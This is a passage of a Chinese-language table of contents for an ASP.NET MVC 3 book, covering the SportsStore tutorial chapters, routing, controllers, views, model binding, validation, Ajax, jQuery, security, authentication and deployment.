- 修正页面计数

### 构建购物车

- 定义购物车实体
- 添加“加入购物车”按钮
- 实现购物车控制器
- 显示购物车内容

### 使用模型绑定

- 创建自定义模型绑定器

### 完成购物车功能

- 从购物车中移除商品
- 添加购物车摘要

### 提交订单

- 扩展领域模型
- 添加结账流程
- 实现订单处理器
- 注册实现
- 完成购物车控制器
- 显示验证错误
- 显示摘要页面

### 总结

## 第 9 章：SportsStore：管理功能

### 添加目录管理

- 创建 CRUD 控制器
- 在仓库中渲染产品网格
- 创建新布局
- 实现列表视图
- 编辑产品
- 创建新产品
- 删除产品

### 保护管理功能

- 设置表单身份验证
- 使用过滤器应用授权
- 创建身份验证提供程序
- 创建账户控制器
- 创建视图

### 图片上传

- 扩展数据库
- 增强领域模型
- 更新实体框架概念模型
- 创建上传用户界面元素
- 将图片保存到数据库
- 实现 GetImage 操作方法
- 显示产品图片

### 总结

# --- 第二部分 --- ASP.NET MVC 3 详解

## 第 10 章：MVC 项目概述

### 使用 Visual Studio MVC 项目

- 使用 Internet 和 Intranet 应用程序控制器
- 理解 MVC 约定

### 调试 MVC 应用程序

- 创建项目
- 启动 Visual Studio 调试器
- 使 Visual Studio 调试器中断
- 使用编辑并继续功能

### 项目级依赖注入

### 总结

## 第 11 章：URL、路由和区域

## 路由系统介绍

- 创建路由项目
- 介绍 URL 模式
- 创建并注册简单路由
- 定义默认值
- 使用静态 URL 段
- 定义自定义段变量
- 定义可选 URL 段
- 定义可变长度路由
- 按命名空间优先选择控制器
- 约束路由
- 路由磁盘文件请求
- 绕过路由系统

### 生成出站 URL

- 准备项目
- 在视图中生成出站 URL
- 在操作方法中生成出站 URL
- 从特定路由生成 URL

### 自定义路由系统

- 创建自定义 RouteBase 实现
- 创建自定义路由处理程序

### 使用区域

- 创建区域
- 填充区域
- 解决控制器歧义问题
- 生成指向区域中操作的链接

### URL 架构最佳实践

- 使 URL 简洁且人性化
- GET 和 POST：选择正确的方法

### 总结

# 第 12 章：控制器和操作

## 控制器介绍



# 目录

- 准备项目
  - 使用 IController 创建控制器
  - 通过派生 Controller 类创建控制器
- 接收输入
  - 从上下文对象获取数据
  - 使用操作方法参数
- 生成输出
  - 理解操作结果
  - 通过渲染视图返回 HTML
  - 将数据从操作方法传递到视图
  - 执行重定向
  - 返回文本数据
  - 返回 XML 数据
  - 返回 JSON 数据
  - 返回文件和二进制数据
  - 返回错误和 HTTP 状态码
  - 创建自定义操作结果
- 总结
- 第 13 章：筛选器
  - 使用筛选器
    - 介绍四种基本筛选器类型
    - 将筛选器应用于控制器和操作方法
    - 使用授权筛选器
    - 使用异常筛选器
    - 使用操作和结果筛选器
    - 使用其他筛选器功能
    - 使用内置筛选器
  - 总结
- 第 14 章：控制器可扩展性
  - 请求处理管道组件
  - 创建控制器工厂
    - 定义自定义控制器工厂
    - 注册自定义控制器工厂
  - 使用内置控制器工厂
    - 命名空间优先级
    - 自定义 DefaultControllerFactory 的控制器创建
  - 创建自定义操作调用器
  - 使用内置操作调用器
    - 使用自定义操作名称
    - 使用操作方法选择
    - 使用操作方法选择器支持 REST 服务
  - 使用专用控制器提升性能
    - 使用无会话控制器
    - 使用异步控制器
  - 总结
- 第 15 章：视图
  - 创建自定义视图引擎
    - 创建自定义 IView
    - 创建 IViewEngine 实现
    - 注册自定义视图引擎
  - 使用 Razor 引擎
    - 理解 Razor 视图渲染
    - 向 Razor 视图添加依赖注入
    - 配置视图搜索位置
  - 向 Razor 视图添加动态内容
- 使用内联代码
  - 使用 HTML 辅助方法
    - 创建内联 HTML 辅助方法
    - 创建外部辅助方法
    - 使用内置 HTML 辅助方法
  - 使用节
    - 测试节是否存在
    - 渲染可选节
  - 使用分部视图
    - 创建分部视图
    - 使用强类型分部视图
  - 使用子操作
    - 创建子操作
    - 渲染子操作
  - 总结
- 第 16 章：模型模板
  - 使用模板化视图辅助方法
    - 样式化生成的 HTML
    - 使用模型元数据
    - 处理复杂类型参数
  - 自定义模板化视图辅助方法系统
    - 创建自定义编辑器模板
    - 创建自定义显示模板
    - 创建通用模板
    - 替换内置模板
    - 使用 ViewData.TemplateInfo 属性
    - 向模板传递额外元数据
  - 理解元数据提供程序系统
    - 创建自定义模型元数据提供程序
    - 自定义数据注解模型元数据提供程序
  - 总结
- 第 17 章：模型绑定
  - 理解模型绑定
  - 使用默认模型绑定器
    - 绑定到简单类型
    - 绑定到复杂类型
    - 绑定到数组和集合
  - 手动调用模型绑定
    - 限制绑定到特定数据源
    - 处理绑定错误
  - 使用模型绑定接收文件上传
  - 自定义模型绑定系统
    - 创建自定义值提供程序
    - 创建依赖感知的模型绑定器
    - 创建自定义模型绑定器
    - 创建模型绑定器提供程序
    - 使用 ModelBinder 特性
  - 总结
- 第 18 章：模型验证
  - 创建项目
  - 显式验证模型
  - 显示验证消息
    - 显示属性级别的验证消息
  - 使用替代验证技术
    - 在模型绑定器中执行验证
    - 使用元数据指定验证规则



*   定义自验证模型
    *   创建自定义验证提供程序
*   执行客户端验证
    *   启用和禁用客户端验证
    *   使用客户端验证
    *   理解客户端验证的工作原理
    *   自定义客户端验证
*   执行远程验证
*   总结
*   第 19 章：非侵入式 Ajax
    *   使用 MVC 非侵入式 Ajax
        *   创建项目
        *   启用和禁用非侵入式 Ajax
        *   使用非侵入式 Ajax 表单
        *   理解非侵入式 Ajax 的工作原理
    *   设置 Ajax 选项
        *   确保优雅降级
        *   在发出 Ajax 请求时向用户提供反馈
        *   在发出请求前提示用户
    *   创建 Ajax 链接
        *   确保链接的优雅降级
    *   使用 Ajax 回调
    *   使用 JSON
        *   为控制器添加 JSON 支持
        *   在浏览器中处理 JSON
        *   在操作方法中检测 Ajax 请求
        *   接收 JSON 数据
    *   总结
*   第 20 章：jQuery
    *   创建项目
    *   引用 jQuery
    *   编写 jQuery 代码
        *   创建 jQuery 沙箱
    *   jQuery 基础理论
        *   理解 jQuery 选择器
        *   使用 jQuery 过滤器
        *   理解 jQuery 方法
        *   等待 DOM 加载
        *   使用 jQuery CSS 方法
        *   操作 DOM
    *   使用 jQuery 事件
    *   使用 jQuery 视觉效果
    *   使用 jQuery UI
        *   引用 jQuery UI
        *   制作更好的按钮
        *   使用滑块
    *   总结
*   --- 第 3 部分 --- 交付成功的 ASP.NET MVC 3 项目
*   第 21 章：安全与漏洞
    *   所有输入均可伪造
        *   伪造 HTTP 请求
    *   跨站脚本攻击与 HTML 注入
        *   理解 XSS 漏洞
        *   Razor HTML 编码
        *   请求验证
        *   JavaScript 字符串编码与 XSS
    *   会话劫持
        *   通过客户端 IP 地址检查进行防御
    *   通过设置 Cookie 的 HttpOnly 标志进行防御
    *   跨站请求伪造
        *   攻击
        *   防御
        *   使用防伪造助手防止 CSRF
    *   SQL 注入
        *   攻击
        *   使用参数化查询进行防御
        *   使用对象关系映射进行防御
    *   安全使用 MVC 框架
        *   不要意外暴露操作方法
        *   不要允许模型绑定更改敏感属性
    *   总结
*   第 22 章：身份验证与授权
    *   使用 Windows 身份验证
    *   使用表单身份验证
        *   设置表单身份验证
        *   使用无 Cookie 表单身份验证
    *   使用成员资格、角色和配置文件
        *   设置并使用成员资格
        *   设置并使用角色
        *   设置并使用配置文件
    *   为何不应使用基于 URL 的授权
    *   使用 IP 地址和域限制访问
    *   总结
*   第 23 章：部署
    *   准备部署应用程序
        *   在部署前检测视图错误
        *   配置动态页面编译
        *   准备 Bin 部署
        *   准备 Web.config 文件以进行转换
        *   准备项目以进行数据库部署
    *   理解 IIS 基础知识
        *   理解网站
        *   理解虚拟目录
        *   理解应用程序池
        *   将网站绑定到主机名、IP 地址和端口
    *   准备服务器以进行部署
    *   部署应用程序
        *   通过复制文件部署应用程序
        *   使用部署包
        *   使用一键发布
    *   总结
*   索引
    *   特殊字符与数字
    *   A
    *   B
    *   C
    *   D
    *   E
    *   F
    *   G
    *   H
    *   I
    *   J
    *   K
    *   L
    *   M
    *   N
    *   O
    *   P
    *   Q
    *   R
    *   S



T
*   U
*   V
*   W
*   X
*   Y
*   Z
